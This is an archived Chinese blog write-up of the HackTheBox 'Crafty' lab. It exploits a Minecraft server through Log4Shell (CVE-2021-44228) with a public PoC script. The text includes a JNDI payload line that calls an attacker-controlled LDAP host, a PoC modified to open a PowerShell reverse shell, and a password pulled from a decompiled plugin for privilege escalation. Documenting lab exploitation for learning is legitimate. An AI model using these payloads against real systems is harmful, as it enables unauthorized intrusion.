---
title: HTB Crafty
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/10/30/htb-crafty
published_at: '2026-10-30'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB Crafty About Crafty is an easy-diffi…
license: 版权归原作者所有
content_hash: sha256:03d18657d8e36638973b54aea3cbcb86699480c2690e288c1938d1f8c5ca3a48
---

> **原文标题**：HTB Crafty
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/10/30/htb-crafty>
> **发布日期**：2026-10-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年10月30日2026年10月30日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB Crafty

#### About

Crafty is an easy-difficulty Windows machine featuring the exploitation of a `Minecraft` server. Enumerating the version of the server reveals that it is vulnerable to pre-authentication Remote Code Execution (RCE), by abusing `Log4j Injection`. After obtaining a reverse shell on the target, enumerating the filesystem reveals that the administrator composed a Java-based `Minecraft` plugin, which when reverse engineered reveals `rcon` credentials. Those credentials are leveraged with the `RunAs` utility to gain Administrative access, compromising the system.

## 信息收集

```bash
sudo nmap --min-rate 10000 -p- -Sn 10.129.230.193

──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --min-rate 10000 -p-  10.129.230.193
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-24 03:56 -0400
Nmap scan report for 10.129.230.193
Host is up (0.27s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT      STATE SERVICE
80/tcp    open  http
25565/tcp open  minecraft

Nmap done: 1 IP address (1 host up) scanned in 14.43 seconds
```

详细信息扫描：

```bash
sudo nmap -sT -sC -sV -O -p80,25565,9001 -Pn 10.129.230.193
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sC -sV -O -p80,25565,9001 -Pn 10.129.230.193
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-24 04:13 -0400
Nmap scan report for 10.129.230.193
Host is up (0.43s latency).

PORT      STATE    SERVICE    VERSION
80/tcp    open     http       Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Did not follow redirect to http://crafty.htb
9001/tcp  filtered tor-orport
25565/tcp open     minecraft  Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (91%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10
Aggressive OS guesses: Microsoft Windows Server 2019 (91%), Microsoft Windows 10 1903 - 22H2 (85%)
No exact OS matches for host (test conditions non-ideal).
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 50.98 seconds
```

![image-20261024162006242](./images/02.webp)

去看看80端口：

![image-20261024162434695](./images/03.webp)

有重定向，写入/etc/hosts:

80端口:

![image-20261024162651043](./images/04.webp)

Join 1277 other players on play.crafty.htb

把play.crafty.htb加入hosts

这么看应该还有其它子域名或者其它路径。

```bash
sudo gobuster vhost -u 10.129.230.193 --domain crafty.htb --append-domain -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -a 'Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36' -H 'Accept-Language: zh-CN' -t 64
```

登子域名结束，我们可以看看目录扫描：

![image-20261025101905779](./images/05.webp)

看看25565端口：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ curl http://10.129.230.193:25565
curl: (1) Received HTTP/0.9 when not allowe
```

![image-20261024163802049](./images/06.webp)

使用http0.9协议：

![image-20261024164151096](./images/07.webp)

其实也是，这是minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100)的服务，这台靶机运行的就是我的世界服务器的服务。

我们去搜索一下这个版本的我的世界游戏有没有CVE:

![image-20261024164611914](./images/08.webp)

大概知道有了。

CVE-2021-44228

https://github.com/MCCTeam/Minecraft-Console-Client/releases/download/20231011-230/MinecraftClient-20231011-230-linux-x64

[MCCTeam/Minecraft-Console-Client: Lightweight console for Minecraft chat and automated scripts. Currently supports up to Minecraft 26.2](https://github.com/MCCTeam/Minecraft-Console-Client/)

这是著名的log4shell:

https://zh.wikipedia.org/wiki/Log4Shell

![image-20261026192648497](./images/09.webp)

https://software-sinner.medium.com/exploiting-minecraft-servers-log4j-ddac7de10847

在文章当中提到的利用脚本是：

https://github.com/kozmer/log4j-shell-poc?source=post_page—–ddac7de10847—————————————–

要求下载java:

共享oracle账号用户下载Java

https://bugmenot.com/view/oracle.com

下载之后解压，然后开启脚本：

```bash
              ~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
FileNotFoundError: [Errno 2] No such file or directory: '/home/kali/Desktop/log4j-shell-poc/jdk1.8.0_20/bin/java'

┌──(venv)─(kali㉿kali)-[~/Desktop/log4j-shell-poc]
└─$ python3 poc.py --userip 10.10.16.70 --webport 8000 --lport 9001

[!] CVE: CVE-2021-44228
[!] Github repo: https://github.com/kozmer/log4j-shell-poc

[+] Exploit java class created success
[+] Setting up LDAP server

[+] Send me: ${jndi:ldap://10.10.16.70:1389/a}

[+] Starting Webserver on port 8000 http://0.0.0.0:8000
Listening on 0.0.0.0:1389
```

![image-20261026194859007](./images/10.webp)

用这个我的世界终端工具可以不用下载游戏：

https://github.com/MCCTeam/Minecraft-Console-Client

可以看到我们以及成功触发漏洞但是却没有收到反弹shell

![image-20261026200750505](./images/11.webp)

在poc.py的源码当中发现触发的是zsh也就是linux的shell，但是我们大的这台靶机是windows机器，所以我们在poc里面进行修改一下：

![image-20261026201036776](./images/12.webp)

调整为powershell之后我们成功获得了shell:

![image-20261026201327725](./images/13.webp)

发现usr.txt:

![image-20261026201611591](./images/14.webp)

查看系统信息：

```bash
PS C:\users\svc_minecraft> systeminfo
systeminfo

Host Name:                 CRAFTY
OS Name:                   Microsoft Windows Server 2019 Standard
OS Version:                10.0.17763 N/A Build 17763
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Server
OS Build Type:             Multiprocessor Free
Registered Owner:          Windows User
Registered Organization:
Product ID:                00429-00521-62775-AA944
Original Install Date:     4/10/2020, 10:48:06 AM
System Boot Time:          10/25/2026, 7:35:51 PM
System Manufacturer:       VMware, Inc.
System Model:              VMware7,1
System Type:               x64-based PC
Processor(s):              2 Processor(s) Installed.
                           [01]: AMD64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
                           [02]: AMD64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
BIOS Version:              VMware, Inc. VMW71.00V.24504846.B64.2501180334, 1/18/2025
Windows Directory:         C:\Windows
System Directory:          C:\Windows\system32
Boot Device:               \Device\HarddiskVolume2
System Locale:             en-us;English (United States)
Input Locale:              en-us;English (United States)
Time Zone:                 (UTC-08:00) Pacific Time (US & Canada)
Total Physical Memory:     4,095 MB
Available Physical Memory: 2,979 MB
Virtual Memory: Max Size:  4,879 MB
Virtual Memory: Available: 2,689 MB
Virtual Memory: In Use:    2,190 MB
Page File Location(s):     C:\pagefile.sys
Domain:                    WORKGROUP
Logon Server:              \\CRAFTY
Hotfix(s):                 N/A
Network Card(s):           1 NIC(s) Installed.
                           [01]: vmxnet3 Ethernet Adapter
                                 Connection Name: Ethernet0
                                 DHCP Enabled:    Yes
                                 DHCP Server:     10.10.10.2
                                 IP address(es)
                                 [01]: 10.129.230.193
                                 [02]: fe80::832b:bdea:f7c1:5a84
                                 [03]: dead:beef::6a0a:8d89:d479:1e48
                                 [04]: dead:beef::162
Hyper-V Requirements:      A hypervisor has been detected. Features required for Hyper-V will not be displayed.
```

不是域，只是一个单独的工作组。

查看用户：

![image-20261026202051920](./images/15.webp)

在pligs里面发现一个jar包，使用smb传输回来：

```bash

```

![image-20261027092608909](./images/16.webp)

![image-20261027092624459](./images/17.webp)

下载sever.jar和pluins里面的jar包，逆向jar包：

![image-20261030141905198](./images/18.webp)

```bash
public final class Playercounter extends JavaPlugin {
  public void onEnable() {
    Rcon rcon = null;
    try {
      rcon = new Rcon("127.0.0.1", 27015, "s67u84zKq8IXw".getBytes());
    } catch (IOException e) {
      throw new RuntimeException(e);
    } catch (AuthenticationException e2) {
      throw new RuntimeException(e2);
    }
```

既然得到了类似于密码的字符串，那么可以拿用户名去逗一下.

查看是否能在当前上下文开启winrm：

```bash
PS C:\users> enable-psremoteing -force
enable-psremoteing -force
enable-psremoteing : The term 'enable-psremoteing' is not recognized as the name of a cmdlet, function, script file,
or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and
try again.
At line:1 char:1
+ enable-psremoteing -force
+ ~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : ObjectNotFound: (enable-psremoteing:String) [], CommandNotFoundException
    + FullyQualifiedErrorId : CommandNotFoundException

PS C:\users> enable-psremoting -force
enable-psremoting -force
enable-psremoting : Access is denied. To run this cmdlet, start Windows PowerShell with the "Run as administrator"
option.
At line:1 char:1
+ enable-psremoting -force
+ ~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : NotSpecified: (:) [Enable-PSRemoting], InvalidOperationException
    + FullyQualifiedErrorId : System.InvalidOperationException,Microsoft.PowerShell.Commands.EnablePSRemotingCommand
```

没有权限。如果获得这个是某个用户的凭据，那么可以runas直接切换用户。

```bash
runas /user:administrator powershell
```

![image-20261030142410472](./images/01.webp)

可以提示输入密码，但是不给输入密码的机会，这是因为我们获得的poershell是基于命令行的，如果是基于图形化界面，那么我们一定是可以输入密码的。

可以使用RunasCS这个windows脚本：

[GitHub – antonioCoco/RunasCs: RunasCs – Csharp and open version of windows builtin runas.exe · GitHub](https://github.com/antonioCoco/RunasCs)

![image-20261030151806309](./images/19.webp)

持久化肯定要反弹shell的，但是我这边连接靶场问题很大，反弹回来的shell一直没有反应。

![image-20261030152023296](./images/20.webp)

![image-20261030152033231](./images/21.webp)

## 总结

考察基本功，windwos渗透用到的RunasCs,基本服务的了解。

[HTB Crafty](https://grrchmy.cn/2026/10/30/htb-crafty/)
<https://grrchmy.cn/2026/10/30/htb-crafty/>

作者
:   清屿

发布于
:   2026年10月30日

更新于
:   2026年10月30日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
